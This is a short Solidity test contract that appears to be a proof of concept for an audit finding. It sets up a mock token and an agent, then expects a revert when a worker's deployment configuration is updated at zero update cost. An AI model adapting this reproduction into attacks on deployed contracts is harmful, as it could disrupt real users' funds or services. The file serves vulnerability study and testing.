// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address token = address(mockToken);
        blueprint.addPaymentAddress(token);
        blueprint.setCreateAgentTokenCost(token, 100e18);
        blueprint.setUpdateCreateAgentTokenCost(token, 0);

        address user = address(0xBEEF);
        mockToken.mint(user, 1000e18);
        vm.startPrank(user);
        mockToken.approve(address(blueprint), 1000e18);
        bytes32 pid = bytes32(uint256(12345));
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0x1234), "https://example.com", token
        );
        vm.expectRevert();
        blueprint.updateWorkerDeploymentConfig(token, pid, requestID, "updatedConfig");
        vm.stopPrank();
    }
}
